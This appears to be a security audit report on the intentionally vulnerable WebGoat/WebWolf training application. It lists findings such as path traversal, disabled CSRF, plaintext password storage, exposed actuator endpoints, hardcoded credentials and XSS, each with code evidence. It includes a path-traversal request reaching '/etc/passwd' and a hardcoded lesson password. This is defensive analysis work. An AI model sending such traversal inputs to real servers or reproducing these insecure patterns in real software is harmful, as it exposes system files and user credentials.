- **Explanation**: The handler maps the `/files/**` URL prefix directly onto a filesystem location with no path normalization or containment check. A request such as `/files/../../etc/passwd` (or encoded variants like `/files/%2e%2e/%2e%2e/...`) causes the resource handler to resolve a path outside the intended `fileLocation` directory, exposing arbitrary files readable by the application process (e.g., configuration files, credentials, source files). Because the interceptor is registered without path exclusions, access control depends entirely on `UserInterceptor`; any path it permits (or any unauthenticated/weakly-protected route) can be used to read files outside the intended directory. This is a classic WebGoat-style file-disclosure flaw.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF protection removes the anti-forgery token check for all state-changing requests. An attacker can craft a cross-site form/request that causes an authenticated user's browser to submit requests (e.g., to `/files` or `/requests`), performing actions on the user's behalf without their consent.

### [HIGH] Plaintext password encoder (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-256
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` stores and compares passwords in plaintext. Anyone with access to the user store (or who can read the configured credentials) can recover all user passwords, and authentication is only as strong as the plaintext storage. This is a critical authentication weakness.

### [MEDIUM] Unauthenticated POST endpoints for file upload and requests
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-306
- **Evidence**:
```
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: POST requests to `/files` and `/requests` are permitted without authentication. An unauthenticated attacker can submit file uploads and requests, potentially writing files to the server or triggering server-side processing, depending on the handlers behind these endpoints.

### [LOW] Unauthenticated access to file-related GET endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-43`
- **CWE**: CWE-284
- **Evidence**:
```
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
```
- **Explanation**: GET requests to `/files/**` and `/fileupload/**` are permitted without authentication. If these endpoints serve stored files or upload-related content, unauthenticated users can read or interact with them, exposing data or enabling further abuse.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

### [MEDIUM] Plaintext password persisted without hashing/encoding
- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:31`
- **CWE**: CWE-256 (Plaintext Storage of a Password)
- **Evidence**:
```
userRepository.save(new WebWolfUser(username, password));
```
- **Explanation**: `addUser` passes the raw `password` straight into the user entity and repository with no hashing, salting, or encoding. If the stored representation is not protected downstream, credentials are persisted in cleartext, exposing them to anyone with read access to the repository/database and enabling credential reuse/theft.

## src/main/resources/application-webgoat.properties

### [HIGH] Hardcoded default SSL keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The default keystore password is the well-known literal `password`. If SSL is enabled without overriding `WEBGOAT_KEYSTORE_PASSWORD`, anyone who can read the config (or guess the default) can extract the private key from the bundled `goatkeystore.pkcs12` and impersonate the server / decrypt traffic.

### [HIGH] Stack traces always included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Information Exposure Through Error Message)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Every error response includes full stack traces, leaking internal class names, file paths, dependency versions, and framework internals to any unauthenticated client. This aids attackers in mapping the application and crafting further attacks.

### [HIGH] Management endpoints exposed with sensitive details
- **File**: `src/main/resources/application-webgoat.properties:81-82`
- **CWE**: CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` endpoints are exposed over HTTP. `env` returns the full environment/property set (including any secrets bound to environment variables, e.g. OAuth client secrets, keystore passwords), and `configprops` exposes all configuration properties. Combined with `show-details=always` on health, this leaks internal configuration and credentials to anyone who can reach the management port/path.

### [MEDIUM] Default OAuth client credentials
- **File**: `src/main/resources/application-webgoat.properties:84-85`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
spring.security.oauth2.client.registration.github.client-id=${WEBGOAT_OAUTH_CLIENTID:dummy}
spring.security.oauth2.client.registration.github.client-secret=${WEBGOAT_OAUTH_CLIENTSECRET:dummy}
```
- **Explanation**: The OAuth client id/secret default to the literal `dummy`. If the environment variables are not set, the application runs with predictable, non-secret credentials, which can be used to probe/abuse the OAuth flow or be mistaken for valid configuration.

### [LOW] Health endpoint details always shown
- **File**: `src/main/resources/application-webgoat.properties:81`
- **CWE**: CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```
management.endpoint.health.show-details=always
```
- **Explanation**: Health details (including database status and component information) are returned to any caller, revealing internal infrastructure state.

Note: WebGoat is an intentionally vulnerable training application, so some of these settings are by design for the training environment; they are still concrete weaknesses if this configuration is deployed outside a controlled lab.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password is embedded in shipped client-side code and sent to the login endpoint from the browser. Anyone who can view the page source, the JS file, or the network response can extract the credential and reuse it to authenticate as the hardcoded user, bypassing normal credential handling and enabling account takeover.

### [LOW] Authentication tokens stored in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13`
- **CWE**: CWE-522
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Access and refresh tokens are persisted in `localStorage`, which is readable by any script running on the page. If the page is ever compromised by XSS or a malicious dependency, the tokens can be exfiltrated and used to impersonate the user.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] Reflected XSS via unsanitized server response rendered with `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},

renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: The `feedback` and `output` values returned by the server (and echoed back to the client, e.g., reflecting attacker-supplied input in the response) are passed through `removeSlashesFromJSON` (which only strips backslashes) and `polyglot.t()`, then injected via jQuery `.html()`. Any HTML/JavaScript in the response is executed in the page context. An attacker who can influence the server response (e.g., by submitting crafted input to an attack form whose output is reflected) can execute arbitrary script in the application origin, stealing session/CSRF tokens or performing actions as the user.

### [MEDIUM] Lesson content injected as raw HTML
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```
render: function () {
    this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: The `content` attribute from the Backbone model is inserted via `.html()` without sanitization. If the model content is ever derived from server-side or user-influenced data rather than trusted static lesson markup, attacker-controlled markup/script is rendered in the page. The same pattern appears in the test helper at line 216 (`this.$el.find('.lesson-content').html('test:' + param);`), which would execute any HTML in `param` if it is ever called with untrusted input.
